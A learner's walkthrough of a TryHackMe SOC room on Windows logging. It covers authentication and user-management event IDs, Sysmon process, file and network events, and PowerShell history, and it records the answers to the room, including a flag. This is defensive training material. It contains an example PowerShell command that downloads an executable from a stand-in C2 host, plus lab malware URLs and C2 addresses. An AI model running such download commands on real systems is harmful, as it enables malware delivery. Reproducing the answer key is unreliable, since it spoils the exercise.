# SOC/L1 - 9.1. Windows Logging for SOC

### Task 1 - Introduction

SOC analysts spend most of their time triaging alerts and hunting threats - using the logs in SIEM. To tell good from bad, analysts have to know the logs well: how they look, how to interpret them, and what malicious action they indicate. 

### Task 2 - What Is Logged

Whenever you start a program, create a file, or just log in to your laptop, the event is processed by your OS. Then, the OS can log the event, meaning it will append a line to some journal, stating the time, action details, and the user behind the action. Every recorded event is called a log, and proper logging ensures that all user and system activity is recorded, thus helping SOC with the following activities:

- **Incident Response**: Logs can show when and how the attack occurred
- **Threat Hunting**: Logs allow you to search for signs of malicious activity
- **Alerting and Triage**: Logs are a building block of any alert or detection rule

**Anatomy of a Log Entry:** Open the logs, as they are stored in a binary format inside the `C:\Windows\System32\winevt\Logs` 

Every EVTX file corresponds to a specific log category. For example, Application Logs contain events logged by user-mode applications like the IIS web server or MS SQL database, and Security Logs capture events like logon attempts, process activity, and user management.

**Reading Event Logs:** To open Event Viewer, search for "Event Viewer" using Windows Search or press `Win + R`, type `eventvwr`, and press Enter. Once the tool is loaded, you may see all system logs parsed, grouped, and ready for analysis:

1. **Log Sources**: Every EVTX file corresponds to a single item on the left panel
2. **Log List**: Each row you see is a single event that contains a few properties you can sort by:
    - **Keywords**: For some events, indicates if the action was successful or not
    - **Date and Time**: The timestamp when the event occurred (system time, not UTC!)
    - **Event ID**: A unique number for the event name (e.g. a failed login is always 4625)
3. **Log Details**: The actual content of the log, in a plaintext or XML format ("Details" tab)
4. **Filters Menu**: Use the "Filter Current Log" and "Find" buttons to filter the logs

![Event Viewer window with four highlighted panels - log sources, list of logs, log details, and filters menu](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1747501193559.png)

 **Answer the questions below**

> Looking at the last screenshot, which event ID describes a successful login?
> 

Security / 4624

### Task 3 - Security Log: Authentication

The Security event log is the one that brings you the most value. The two most important Security logs: Successful Logon (**4624**) and Failed Logon (**4625**).

**4624** (Successful Logon) Detect suspicious RDP/network logins and identify the attack starting point.

**4625** (Failed Logon) Detect brute force, password spraying, or vulnerability scanning.

**Structure of 4624** 

![image.png](SOC%20L1%20-%209%201%20Windows%20Logging%20for%20SOC/image.png)

**Detect RDP Brute Force**  
1. Open Security logs and filter for **4625** event ID (Failed login attempts)
2. Look for events with Logon Type **3** and **10** (Network and RDP logins)
    ◦ For most modern systems, the logon type will be **3** (since [NLA(opens in new tab)](https://superops.com/rmm/what-is-network-level-authentication) is enabled by default)
    ◦ For older or misconfigured systems, the logon type will be **10** (since NLA is not used)
3. Every event is now worth your attention, but the main red flags are:
    ◦ Many attempted users like **admin**, **helpdesk**,  and **cctv** (Indicates password spraying)
    ◦ Many login failures on a single account, usually **Administrator** (Indicates brute force)
    ◦ Workstation Name does not match a corporate pattern (e.g. **kali** instead of **THM-PC-06**)
    ◦ Source IP is not expected (e.g. your printer trying to connect to your Windows Server)

**Analyse RDP Logons** 
1. Open Security logs and filter for **4624** event ID (Successful logins)
2. Look for events with Logon Type **10** (RDP logins)
    ◦ If [NLA(opens in new tab)](https://superops.com/rmm/what-is-network-level-authentication) is enabled, every RDP logon event is preceded by another **4624** with logon type **3**
    ◦ To get a real Workstation Name, you need to check the preceding logon type **3** event
3. Your red flags are either a preceding brute force or a suspicious source IP / hostname
4. If you assume that the login was indeed malicious, find out what happened next:
    ◦ Windows assigns a Logon ID to every successful login (e.g. 0x5D6AC)
    ◦ Logon ID is a unique session identifier. Save it for future analysis!Answer the questions below
Open the "**Practice-Security.evtx**" file on the VM's Desktop.
Which IP performed a brute force of the THM-PC?Correct Answer
Which user has been breached as a result of the attack?Correct Answer
What was the Logon ID of the malicious RDP login?
Note: The login you are looking for has a Logon Type 10.Correct Answer
****

**Answer the questions below**

![User profile photo.](https://tryhackme.com/_next/static/media/avatar.ebbf6d3be11b4b7c.svg)

> Open the "Practice-Security.evtx" file on the VM's Desktop.
Which IP performed a brute force of the THM-PC?
> 

10.10.53.248 (We need to investigate Event ID 4625 for a brute-force attack)

![image.png](SOC%20L1%20-%209%201%20Windows%20Logging%20for%20SOC/image%201.png)

  

> Which user has been breached as a result of the attack?
> 

Administrator

> What was the Logon ID of the malicious RDP login?
Note: The login you are looking for has a Logon Type 10.
> 

0x183C36D

![image.png](SOC%20L1%20-%209%201%20Windows%20Logging%20for%20SOC/image%202.png)

 

### Task 4 - Security Log: User Management

| **Event ID** | **Description** | **Malicious Usage** |
| --- | --- | --- |
| **4720** / **4722** / **4738** | A user account was
created / enabled / changed | Attackers might create a backdoor account or even enable an old one to avoid detection |
| **4725** / **4726** | A user account was
disabled / deleted | In some advanced cases, threat actors may disable privileged SOC accounts to slow down their actions |
| **4723** / **4724** | A user changed their password /
User's password was reset | Given enough permissions, threat actors might reset the password and then access the required user |
| **4732** / **4733** | A user was added to /
removed from a security group | Attackers often add their backdoor accounts to privileged groups like "[Administrators(opens in new tab)](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups#administrators)" |

**Structure of User Management Events**
All user management events have a similar structure and can be split into three parts: who did the action (Subject), who was the target (Object), and which exact changes were made (Details):
1. **Subject**: The account doing the action. Note the Logon ID field - you can use it to correlate this event with the preceding 4624 login event!
2. **Object**: This can be named differently depending on an event ID (e.g. New Account or Member), but it always means the same - the target of the action.
3. **Details**: A target group for 4732 and 4733 events, or new user's attributes like full name or password expiration settings for the 4720 event.

![Screenshots and structure of 4720, 4732, and 4724 logs demonstrating that they share most of the fields like the source and target user](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1749158502421.svg)

**Hunt for Backdoored Users**  

1. Open Security logs and filter for **4720** / **4732** event IDs
2. Manually review every event; your red flags are:
    - No one from your IT department can confirm the action
    - Changes were made during non-working hours or on weekends
    - The subject user's name is unknown or unexpected to you(e.g. "**adm.old.2008**" creating new Windows users)
    - The target user's name does not follow a usual naming pattern(e.g. "**backup**" instead of "**thm_svc_backup**")
3. If you confirmed that the action was malicious, find out the login details:
    - Copy the **Logon ID** field from your **4720** / **4732** event
    - Find the corresponding login event with the same Logon ID
    - Refer to the workbooks from the previous task for further analysis

**Answer the questions below**

> Continue with the "Practice-Security.evtx" file on the VM's Desktop.
Which user was created by the attacker soon after the RDP login?
> 

![User profile photo.](https://tryhackme.com/_next/static/media/avatar.ebbf6d3be11b4b7c.svg)

svc_sysrestore (Filter: Event ID 4720 – User account created)

![image.png](SOC%20L1%20-%209%201%20Windows%20Logging%20for%20SOC/image%203.png)

> Which two privileged groups was the backdoor user added to?
(Answer in alphabetical order, e.g. "Administrators, Power Users")
> 

Backup Operators, Remote Desktop Users (Filter 4732 - member was added to a security group)

> Does the Logon ID field match what you saw in the previous task (Yea/Nay)?
> 

Yea (compare with subjectlogonID)

### Task 5 - Sysmon: Process Monitoring

| **Event Code** | **Purpose** | **Limitations** |
| --- | --- | --- |
| **4688**
(Security Log: Process Creation) | Log an event every time a new process is launched, including its command line and parent process details | Disabled by default, you need to enable it by following the [official documentation(opens in new tab)](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/component-updates/command-line-process-auditing) |
| **1**
(Sysmon: Process Creation) | Replace 4688 event code and provide more advanced fields like process hash and its signature | Sysmon is an external tool not installed by default. Check out the [Sysmon official page](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) |

**Sysmon** is a free tool from the Microsoft Sysinternals suite that became a de facto standard for advanced monitoring in addition to the default system logs.  

![Comparison screenshot demonstrating the differences between 4688 and Sysmon 1 event IDs](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1747515709432.svg)

**Sysmon Event ID 1 in Action**
As you can see on the screenshot above, event ID 1 has a lot of different fields, the most important of which can be grouped as:
• **Process Info**: Context of the launched process, including its PID, path (image), and command line
• **Parent Info**: Context of the parent process, very useful to build a process tree or an attack chain
• **Binary Info**: Process hash, signature, and PE metadata. You will need it for more advanced rooms
• **User Context**: A user running the process and, most importantly, Logon ID - same as in the Security logs

**Analyse Process Launch** 
1. Open Sysmon logs and filter for event ID **1**
2. Review the fields from the process and binary info groups. The red flags are:
    ◦ Image is in an uncommon directory like **C:\Temp** or **C:\Users\Public**
    ◦ Process is suspiciously named like **aa.exe** or **jqyvpqldou.exe**
    ◦ Process hash (MD5 or SHA256) matches as malware on [VirusTotal(opens in new tab)](https://www.virustotal.com/gui/home/search)
3. Review the fields from the parent process group. The red flags are:
    ◦ Parent matches red flags from step 2 (suspicious name, path, or hash)
    ◦ Parent is not expected (e.g. Notepad launching some CMD commands)
4. If still in doubt, go up the process tree until you are confident in your verdict:
    ◦ Find the preceding event where **ProcessId** equals **ParentProcessId** in your event
    ◦ Analyze it by following steps 2 and 3 (suspicious parent, name, path, or hash)
5. Finally, trace the attack chain by filtering all Security and Sysmon events with the same Logon ID 

![User profile photo.](https://tryhackme.com/_next/static/media/avatar.ebbf6d3be11b4b7c.svg)

**Answer the questions below**

> Open the "Practice-Sysmon.evtx" file on the VM's Desktop.  Which web browser does Sarah use to browse the web?
> 

Google Chrome (`GoogleUpdater` is the official, modern background updating service used by Google to maintain **Google Chrome** and install security patches or version updates automatically. Filter eventID 1)

![image.png](SOC%20L1%20-%209%201%20Windows%20Logging%20for%20SOC/image%204.png)

> Which file did Sarah download from the browser?
> 

C:\Users\sarah.miller\Downloads\ckjg.exe (**`ParentImage`** field specifies the full file path of the executable file that spawned (launched) the process being logged.)

![image.png](SOC%20L1%20-%209%201%20Windows%20Logging%20for%20SOC/image%205.png)

> Which URL was the file downloaded from?
Note: Use other Sysmon events to find out!
> 

[http://gettsveriff.com/bgj3/ckjg.exe](http://gettsveriff.com/bgj3/ckjg.exe)

![image.png](SOC%20L1%20-%209%201%20Windows%20Logging%20for%20SOC/image%206.png)

Check the hash on VirusTotal; it can be found under the Community tab.

### Task 6 - Sysmon: Files and Network

| **Event ID** | **Security Log Alternative** | **Event Purpose** |
| --- | --- | --- |
| **11 / 13**
(File Create / Registry Value Set) | **4656** for file changes and **4657** for registry changes, both disabled by default | Detect files dropped by malware or its changes to the registry (e.g. for persistence) |
| **3 / 22**
(Network Connection / DNS Query) | No direct alternative, requires additional firewall and DNS configuration | Detect traffic from untrusted processes or to known malicious destinations |

![Structures of various Sysmon events highlighting that all of them share the same process-related fields and have to be correlated with event ID 1 to get full process context](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1747598427278.svg)

**Analyse Process Activities** 
1. Copy the **ProcessId** field from the event ID **1**
2. Search for other Sysmon events with the same **ProcessId**
3. Your red flags for network connection events are:
    ◦ Connection to external IPs on port **80** or on non-standard ports like **4444**
    ◦ Connection to known malicious IPs (e.g. by checking on [VirusTotal(opens in new tab)](https://www.virustotal.com/gui/home/search))
    ◦ DNS queries to suspicious domains (*.top, *.click, or hpdaykfpadvsl.com)
4. Your red flags for file and registry changes are:
    ◦ Files dropped to staging directories like **C:\Temp** or **C:\Users\Public**
    ◦ Dropped file is a script (**.bat** or **.ps1**) or an executable file (**.exe** or **.com**)
    ◦ Created files or registry keys are used for persistence (soon on it later!)

**Answer the questions below**

> Continue with the "Practice-Sysmon.evtx" file on the VM's Desktop.
Which file was created by the downloaded malware to persist on the host?
> 

C:\Users\sarah.miller\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\DeleteApp.url (Filter: Sysmon Event ID 11 – File creation)

![image.png](SOC%20L1%20-%209%201%20Windows%20Logging%20for%20SOC/image%207.png)

> What is the Command & Control server malware connected to?
> 

193.46.217.4:7777 (Filter: Sysmon Event ID 3 for C2)

![image.png](SOC%20L1%20-%209%201%20Windows%20Logging%20for%20SOC/image%208.png)

> Finally, which domain does the malicious IP correspond to?
> 

[hkfasfsafg.click](http://hkfasfsafg.click) (Investigate the IP address on VirusTotal and check the Relations tab.)

### Task 7 - PowerShell: Logging Commands

Although attackers frequently abuse PowerShell to run malicious commands, read sensitive files, and download malware, basic process creation logs (Event ID 1) only show that PowerShell was executed—not the specific commands run. Because PowerShell executes multiple commands within a single session without spawning new processes, standard process-creation logging like Sysmon cannot capture its internal activity, requiring alternative logging methods.

```powershell
PS C:\> Get-ChildItem
PS C:\> Get-Content secrets.txt
PS C:\> Get-LocalUser; Get-LocalGroup
PS C:\> Invoke-WebRequest http://c2server.thm/a.exe -OutPath C:\Temp\a.exe
```

**Get-ChildItem** : Lists all files and subdirectories in the current directory (`C:\`)

**Get-Content secrets.txt :** Reads and displays the text inside the `secrets.txt` file.
**Get-LocalUser; Get-LocalGroup :** Runs two commands in one line (separated by `;`):

Last command: Downloads an executable file (`a.exe`) from a remote server (`c2server.thm`) and saves it locally to `C:\Temp\a.exe`.

**PowerShell Command History Logging** using the `ConsoleHost_history.txt` file. It shows how commands typed into a PowerShell prompt are logged to a text file on disk in real time. Sends an HTTP request to `[https://tryhackme.com](https://tryhackme.com)` and stores the HTTP response object in the variable `$response`.

`ConsoleHost_history.txt`) contains **the exact same three commands** executed in the terminal above.

![Screenshot of PowerShell terminal with multiple entered commands, and a screenshot from the history file opened in Notepad showing that all commands were logged to the file](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1747606169584.png)

- The history file is very useful for tracking malicious actions like system discovery or malware download
- The history file is created for every user, meaning that you may see five files if there are five active system users
- It survives system reboots unless manually deleted and saves all PowerShell commands entered for all time
- It does not log command outputs and does not show script content (e.g. when running `powershell .\script.ps1`)

**Answer the questions below**

> Review the Administrator's PS history on the attached VM.
Which PowerShell command was executed first?
> 

Get-ComputerInfo ( Go to directory: C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine )

> When did the Administrator run the first PS command? (Format: April 18, 2025)
Note: You might need to right-click the history file and open "Properties" to get the answer!
> 

May 18, 2025 (right-click the history file and open "Properties”)

> Can you find the flag stored in the PowerShell history? (Format: THM{...})
Note: You might want to check the PS history of other local users!
> 

THM{it_was_me!} (Go to directory: C:\Users\thm.bob\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine )